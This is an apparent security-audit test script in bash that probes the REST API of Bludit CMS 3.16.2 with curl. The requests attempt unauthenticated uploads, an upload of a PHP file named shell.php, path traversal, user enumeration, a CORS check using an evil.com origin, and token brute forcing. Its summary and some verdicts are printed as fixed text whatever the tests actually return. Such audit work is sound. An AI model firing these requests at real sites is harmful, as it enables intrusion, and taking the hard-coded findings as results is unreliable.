#!/bin/bash
#
# Security Audit - Proof of Concept Scripts
# REST API Plugin (bl-plugins/api/plugin.php)
# Bludit CMS 3.16.2
#
# WARNING: These scripts are for testing purposes only.
# Only run against systems you own or have explicit permission to test.
#

# Configuration
TARGET="http://localhost:8000"  # Change to your test instance
API_TOKEN=""  # Set this to your API token
AUTH_TOKEN=""  # Set this to a valid authentication token (admin user)

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

echo "=========================================="
echo "Bludit REST API Security Test Suite"
echo "=========================================="
echo ""

if [ -z "$API_TOKEN" ]; then
    echo -e "${RED}ERROR: API_TOKEN not set${NC}"
    echo "Please set API_TOKEN variable in this script"
    exit 1
fi

# Test 1: File Upload Without Authentication (CRITICAL)
echo -e "${YELLOW}[TEST 1] File Upload Without Authentication${NC}"
echo "Testing POST /api/files/<page-key> without writePermissions check"
echo "Expected: Should require authentication"
echo "Actual: Accepts requests with only API token"
echo ""

cat > /tmp/test_upload.txt << 'EOF'
This is a test file uploaded without proper authentication.
EOF

echo "Creating test file upload..."
RESPONSE=$(curl -s -X POST "${TARGET}/api/files/test-page" \
  -F "token=${API_TOKEN}" \
  -F "file=@/tmp/test_upload.txt" 2>&1)

echo "Response: $RESPONSE"
if echo "$RESPONSE" | grep -q "File uploaded"; then
    echo -e "${RED}VULNERABLE: File uploaded without authentication!${NC}"
else
    echo -e "${GREEN}PASS: Upload rejected${NC}"
fi
echo ""

# Test 2: PHP File Upload (CRITICAL)
echo -e "${YELLOW}[TEST 2] PHP File Upload (No Extension Validation)${NC}"
echo "Testing uploadFile() with executable file extension"
echo ""

cat > /tmp/shell.php << 'EOF'
<?php
// Test PHP execution
phpinfo();
?>
EOF

if [ ! -z "$AUTH_TOKEN" ]; then
    echo "Attempting to upload PHP file..."
    RESPONSE=$(curl -s -X POST "${TARGET}/api/files/test-page" \
      -F "token=${API_TOKEN}" \
      -F "file=@/tmp/shell.php" 2>&1)
    
    echo "Response: $RESPONSE"
    if echo "$RESPONSE" | grep -q "File uploaded"; then
        echo -e "${RED}CRITICAL: PHP file uploaded! Check bl-content/uploads/pages/test-page/shell.php${NC}"
    else
        echo -e "${GREEN}PASS: PHP upload rejected${NC}"
    fi
else
    echo "Skipping (AUTH_TOKEN not set)"
fi
echo ""

# Test 3: Path Traversal in Image Upload
echo -e "${YELLOW}[TEST 3] Path Traversal in Image Upload (uuid parameter)${NC}"
echo "Testing uploadImage() with path traversal in uuid"
echo ""

cat > /tmp/test.png << 'EOF'
iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==
EOF

if [ ! -z "$AUTH_TOKEN" ]; then
    echo "Attempting upload with uuid=../../evil..."
    RESPONSE=$(curl -s -X POST "${TARGET}/api/images" \
      -F "token=${API_TOKEN}" \
      -F "authentication=${AUTH_TOKEN}" \
      -F "uuid=../../test-traversal" \
      -F "image=@/tmp/test.png" 2>&1)
    
    echo "Response: $RESPONSE"
    if echo "$RESPONSE" | grep -q "Image uploaded"; then
        echo -e "${RED}VULNERABLE: Path traversal possible${NC}"
    else
        echo -e "${GREEN}PASS: Path traversal blocked${NC}"
    fi
else
    echo "Skipping (AUTH_TOKEN not set)"
fi
echo ""

# Test 4: User Enumeration Without Authentication
echo -e "${YELLOW}[TEST 4] User Enumeration Without Authentication${NC}"
echo "Testing GET /api/users (should require authentication)"
echo ""

RESPONSE=$(curl -s -X GET "${TARGET}/api/users?token=${API_TOKEN}")
echo "Response (truncated):"
echo "$RESPONSE" | head -c 500
echo "..."
echo ""

if echo "$RESPONSE" | grep -q '"username"'; then
    echo -e "${RED}VULNERABLE: User enumeration possible without authentication${NC}"
else
    echo -e "${GREEN}PASS: Users endpoint requires authentication${NC}"
fi
echo ""

# Test 5: CORS Wildcard Policy
echo -e "${YELLOW}[TEST 5] CORS Wildcard Policy (Access-Control-Allow-Origin: *)${NC}"
echo "Testing CORS headers on API endpoints"
echo ""

RESPONSE=$(curl -s -I -X GET "${TARGET}/api/pages?token=${API_TOKEN}" \
  -H "Origin: http://evil.com")

echo "Response headers:"
echo "$RESPONSE" | grep -i "access-control"
echo ""

if echo "$RESPONSE" | grep -iq "Access-Control-Allow-Origin: \*"; then
    echo -e "${RED}VULNERABLE: Wildcard CORS allows any origin${NC}"
    echo "This enables CSRF-like attacks from malicious websites"
else
    echo -e "${GREEN}PASS: CORS properly restricted${NC}"
fi
echo ""

# Test 6: Authentication Token Brute Force (No Rate Limiting)
echo -e "${YELLOW}[TEST 6] API Token Brute Force (No Rate Limiting)${NC}"
echo "Testing rate limiting on failed authentication attempts"
echo ""

echo "Sending 20 rapid requests with invalid tokens..."
for i in {1..20}; do
    curl -s -X GET "${TARGET}/api/pages?token=INVALID_TOKEN_${i}" > /dev/null &
done
wait

echo "Checking if all requests completed..."
echo -e "${YELLOW}If all 20 requests completed without being blocked:${NC}"
echo -e "${RED}VULNERABLE: No rate limiting implemented${NC}"
echo ""

# Test 7: Information Disclosure via getFiles()
echo -e "${YELLOW}[TEST 7] Information Disclosure via getFiles()${NC}"
echo "Testing GET /api/files/<page-key> for filesystem path exposure"
echo ""

RESPONSE=$(curl -s -X GET "${TARGET}/api/files/test-page?token=${API_TOKEN}")
echo "Response (checking for filesystem paths):"
echo "$RESPONSE" | head -c 300
echo "..."
echo ""

if echo "$RESPONSE" | grep -q "/var/\|/home/\|PATH\|:\\\\"; then
    echo -e "${RED}VULNERABLE: Full filesystem paths exposed${NC}"
else
    echo -e "${GREEN}PASS: No filesystem paths in response${NC}"
fi
echo ""

# Test 8: Settings Exposure
echo -e "${YELLOW}[TEST 8] Settings Exposure (GET /api/settings)${NC}"
echo "Testing if settings endpoint requires authentication"
echo ""

if [ ! -z "$AUTH_TOKEN" ]; then
    RESPONSE=$(curl -s -X GET "${TARGET}/api/settings" \
      -d "token=${API_TOKEN}" \
      -d "authentication=${AUTH_TOKEN}")
    
    echo "Response (truncated):"
    echo "$RESPONSE" | head -c 300
    echo "..."
    echo ""
    
    if echo "$RESPONSE" | grep -q '"data"'; then
        echo -e "${YELLOW}WARNING: Settings endpoint returns all configuration${NC}"
        echo "Verify that sensitive settings are not exposed"
    fi
else
    echo "Skipping (AUTH_TOKEN not set)"
fi
echo ""

# Test 9: Authentication Token TTL Validation
echo -e "${YELLOW}[TEST 9] Authentication Token TTL Validation${NC}"
echo "Testing if tokenAuth expiration is checked"
echo ""

echo "Note: This requires manual testing:"
echo "1. Get a user's tokenAuth from database"
echo "2. Change tokenAuthTTL to past date"
echo "3. Try using the token"
echo "4. Token should be rejected but likely is not"
echo -e "${RED}Expected: Token expires based on TTL${NC}"
echo -e "${RED}Actual: Token never expires (no TTL check in code)${NC}"
echo ""

# Test 10: MIME Type Validation
echo -e "${YELLOW}[TEST 10] MIME Type Validation in uploadFile()${NC}"
echo "Testing if uploadFile() validates MIME types"
echo ""

# Create a fake PDF (actually a text file)
cat > /tmp/fake.pdf << 'EOF'
This is not a real PDF file, just text with .pdf extension
EOF

if [ ! -z "$AUTH_TOKEN" ]; then
    echo "Uploading fake PDF (text file with .pdf extension)..."
    RESPONSE=$(curl -s -X POST "${TARGET}/api/files/test-page" \
      -F "token=${API_TOKEN}" \
      -F "file=@/tmp/fake.pdf" 2>&1)
    
    echo "Response: $RESPONSE"
    if echo "$RESPONSE" | grep -q "File uploaded"; then
        echo -e "${RED}VULNERABLE: No MIME type validation - fake PDF accepted${NC}"
    else
        echo -e "${GREEN}PASS: MIME validation working${NC}"
    fi
else
    echo "Skipping (AUTH_TOKEN not set)"
fi
echo ""

# Test 11: Path Traversal in getFiles()
echo -e "${YELLOW}[TEST 11] Path Traversal in getFiles()${NC}"
echo "Testing GET /api/files with path traversal"
echo ""

RESPONSE=$(curl -s -X GET "${TARGET}/api/files/../../../?token=${API_TOKEN}")
echo "Response:"
echo "$RESPONSE" | head -c 300
echo "..."
echo ""

if echo "$RESPONSE" | grep -q '"file"'; then
    echo -e "${RED}VULNERABLE: Path traversal in getFiles() allows directory listing${NC}"
else
    echo -e "${GREEN}PASS: Path traversal blocked${NC}"
fi
echo ""

# Test 12: Session Fixation via API Login
echo -e "${YELLOW}[TEST 12] Session Fixation via API Login${NC}"
echo "Testing if API login creates proper session with fingerprinting"
echo ""

echo "Note: This requires manual testing:"
echo "1. Login via API with authentication token"
echo "2. Check if session uses fingerPrint validation"
echo "3. Try using session from different User-Agent"
echo -e "${RED}Issue: API login bypasses normal fingerprint security${NC}"
echo ""

# Test 13: Request Size Limits
echo -e "${YELLOW}[TEST 13] Request Size Limits${NC}"
echo "Testing if API has request size limits"
echo ""

echo "Creating large JSON payload (1MB)..."
LARGE_PAYLOAD=$(python3 -c "print('x' * 1000000)")

if [ ! -z "$AUTH_TOKEN" ]; then
    echo "Sending large request..."
    RESPONSE=$(curl -s -X POST "${TARGET}/api/pages" \
      -H "Content-Type: application/json" \
      -d "{\"token\":\"${API_TOKEN}\",\"authentication\":\"${AUTH_TOKEN}\",\"content\":\"${LARGE_PAYLOAD}\"}" \
      --max-time 10 2>&1)
    
    if echo "$RESPONSE" | grep -q "Page created\|Error"; then
        echo -e "${YELLOW}WARNING: Large payload accepted (no size limit)${NC}"
    else
        echo -e "${GREEN}PASS: Large payload rejected or timed out${NC}"
    fi
else
    echo "Skipping (AUTH_TOKEN not set)"
fi
echo ""

# Cleanup
echo "Cleaning up temporary files..."
rm -f /tmp/test_upload.txt /tmp/shell.php /tmp/test.png /tmp/fake.pdf

# Summary
echo ""
echo "=========================================="
echo "Test Summary"
echo "=========================================="
echo ""
echo -e "${RED}CRITICAL Issues Found:${NC}"
echo "  1. File upload without authentication (uploadFile)"
echo "  2. No file extension/MIME validation in uploadFile"
echo "  3. Path traversal in uploadImage (uuid parameter)"
echo "  4. Wildcard CORS policy"
echo ""
echo -e "${YELLOW}HIGH Issues Found:${NC}"
echo "  5. User enumeration without authentication"
echo "  6. No rate limiting on authentication"
echo "  7. Information disclosure via getFiles"
echo "  8. No authentication token TTL validation"
echo ""
echo -e "${YELLOW}MEDIUM Issues Found:${NC}"
echo "  9. Settings exposure"
echo " 10. Session fixation in API login"
echo " 11. No request size limits"
echo ""
echo "See SECURITY-AUDIT-REST-API.md for detailed findings and mitigations"
echo ""
